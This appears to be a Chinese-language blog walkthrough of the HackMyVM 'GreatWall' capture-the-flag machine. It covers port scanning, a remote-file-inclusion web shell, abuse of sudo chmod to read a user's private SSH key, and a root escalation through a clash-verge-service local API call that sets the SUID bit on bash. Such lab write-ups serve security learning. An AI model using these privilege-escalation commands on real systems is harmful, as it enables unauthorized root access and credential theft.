---
date: 2025-09-08T09:15:04+08:00
title : 'HackMyVM-GreatWall'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.247 --min-rate 5000 -oN nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-07 21:22 EDT
Nmap scan report for motto.hmv (192.168.31.247)
Host is up (0.00042s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:EA:A7:A8 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 26.53 seconds
```

给了一个页面，这里我试了试能不能访问外网(https://www.baidu.com)，是不能的

在尝试能不能访问本机的东西，我尝试 ../../../../../../etc/passwd

提示 nonono~ 应该进行了一些过滤

那我们尝试一下 remote file inclusion

尝试一下可不可以加载 PHP 文件

很明显，可以，我们看一下不允许的函数

直接反弹shell，失败，用马去连接吧

```text
(www-data:/var/www/html) $ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/bash
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
wall:x:1000:1000:wall,,,:/home/wall:/bin/bash

(www-data:/home) $ sudo -l
Matching Defaults entries for www-data on greatwall:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty
User www-data may run the following commands on greatwall:
    (wall) NOPASSWD: /bin/chmod
(www-data:/home) $ sudo -u wall /bin/chmod 777 wall
(www-data:/home) $ ls
wall
(www-data:/home) $ cd wall
(www-data:/home/wall) $ ls
user.flag
(www-data:/home/wall) $ ls -la
total 32
drwxrwxrwx 4 wall wall 4096 May 11 02:41 .
drwxr-xr-x 3 root root 4096 May 10 18:54 ..
lrwxrwxrwx 1 root root    9 May 11 00:15 .bash_history -> /dev/null
-rwx------ 1 wall wall  220 May 10 18:54 .bash_logout
-rwx------ 1 wall wall 3526 May 10 18:54 .bashrc
drwx------ 3 wall wall 4096 May 11 00:18 .local
-rwx------ 1 wall wall  807 May 10 18:54 .profile
drwxr-xr-x 2 wall wall 4096 May 11 02:41 .ssh
-rwx------ 1 wall wall 1808 May 11 00:25 user.flag
(www-data:/home/wall) $ sudo -u wall /bin/chmod 777 user.flag
(www-data:/home/wall) $ cat user.flag
                                                          .'.
                                                      .':ldd.
                                                  .,:oddddd:
                                              .,cdddddddddd
                                          .,cddddddddddddd:
                                      .;lddddddddddddddddd.
                                  .;lddddddddddddddddddddl
                              .,cddddddddddddccoddddddddd.
                          .;cdddddddddddddl,.:ddddddddddc
                     .';lddddddddddddddo;. ,dddddddddddd.
                 .':lddddddddddddddddc.  'oddddddddddddc
             .':odddddddddddddddddl,   .cdddddddddddddd.
         .':oddddddddddddddddddd:.    ;dddddddddddddddo
      ';lddddddddddddddddddddl,     'odddddddddddddddd'
       ..,:lodddddddddddddo;.     .cdddddddddddddddddl
             ..';codddddc.      .:ddddddddddddddddddd.
                    ..'        ,ddddddddddddddddddddc
                              ;ldddddddddddddddddddd.
                                 ..';clddddddddddddc
                                        ..,:loddddd.
                             .c:,..           ..',:
                             'ddddd'
                             'dddl.
                             ,dd,
                             ;o.
                             .
flag{b088764475fa2a0a962fb9154f41c5b6}

(www-data:/home/wall/.ssh) $  sudo -u wall /bin/chmod 777 id_rsa

(www-data:/home/wall/.ssh) $ cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEA6yJfWc4tk8pNs4Em7Kpgb7kqMmqqB1wv6RDfLhVbaGkWlhuAPxX8
...
8yNNSDFjwIagasiPHWcsjg6xi09kNFYvw20bQNjhDF4yh/bNieYpjyqlzaKdZEVnG2kPnv
XqKg7j4rnHclz+HWgwHf+zBGq3a7QKSHs0XqM+Uh54Y6JOphHFLljpV6c6cKQjqB0u4fSP
QMXdH6a7iy89MAAAAOd2FsbEBncmVhdHdhbGwBAgMEBQ==
-----END OPENSSH PRIVATE KEY-----
(www-data:/home/wall/.ssh) $ ls -la
total 20
drwxr-xr-x 2 wall wall 4096 May 11 02:41 .
drwxrwxrwx 4 wall wall 4096 May 11 02:41 ..
-rw-r--r-- 1 wall wall  568 May 11 02:41 authorized_keys
-rwxrwxrwx 1 wall wall 2602 May 11 02:41 id_rsa
-rw-r--r-- 1 wall wall  568 May 11 02:41 id_rsa.pub

(www-data:/home/wall/.ssh) $ sudo -u wall /bin/chmod 600 id_rsa
(www-data:/home/wall/.ssh) $ cd ..
(www-data:/home/wall) $ cd ..

(www-data:/home) $ sudo -u wall /bin/chmod 700 wall
(www-data:/home) $ ls -la
total 12
drwxr-xr-x  3 root root 4096 May 10 18:54 .
drwxr-xr-x 18 root root 4096 May 10 18:53 ..
drwx------  4 wall wall 4096 May 11 02:41 wall

$ ssh wall@192.168.31.247 -i id_rsa

wall@greatwall:~$ id
uid=1000(wall) gid=1000(wall) groups=1000(wall),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev)

wall@greatwall:~$ sudo -l
Matching Defaults entries for wall on greatwall:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User wall may run the following commands on greatwall:
    (ALL) NOPASSWD: /usr/bin/systemctl start clash-verge-service
wall@greatwall:~$ ls -la /etc/systemd/system/clash-verge-service.service
-rw-r--r-- 1 root root 256 May 11 01:28 /etc/systemd/system/clash-verge-service.service
```

可以在这里查看文献 https://linux.do/t/topic/639447

```text
wall@greatwall:~$ sudo /usr/bin/systemctl start clash-verge-service
wall@greatwall:~$ echo '#!/bin/bash' > /tmp/exp.sh
wall@greatwall:~$ echo 'chmod +s /bin/bash' >> /tmp/exp.sh
wall@greatwall:~$ chmod +x /tmp/exp.sh
wall@greatwall:~$ curl http://127.0.0.1:33211/start_clash -X POST -H 'Content-Type: application/json' -d '{"core_type": "verge-mihome","bin_path": "/tmp/exp.sh","config_dir": "","config_file": "/tmp/exp.sh","log_file": ""}'
{"code":0,"msg":"ok","data":null}

wall@greatwall:~$ bash -p
bash-5.2# id
uid=1000(wall) gid=1000(wall) euid=0(root) egid=0(root) groups=0(root),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),1000(wall)

bash-5.2# cat r007.7x7oZzZzZzzzz
                       ,'.                    ,',
                      ,''',.                .,'',
                      ,''''''              .'''''.
                     .''''''''............''''''';
                     ;''''''''''''''''''''''''''''
                     ''''''''''''''''''''''''''''',
                    ....'''''''''''''''''''''''...,
                    ,.....;xkl'...........'dkd,.....
                    ,.....OMMM;...........cMMMd.....
                   .......'cl,.............;l:.....;
                   '.............':cc:,.............
                   ,.................................
                   .................................,
                  ...................................
                  ....................................
         ....     ,..................................'
        ...       ...................................,
        ,..      .....................................
        ...'     ......................................
          ....   '.....................................
             .........................................'

flag{b3d2a9f34869484b74db97411cf1eb3b}
```
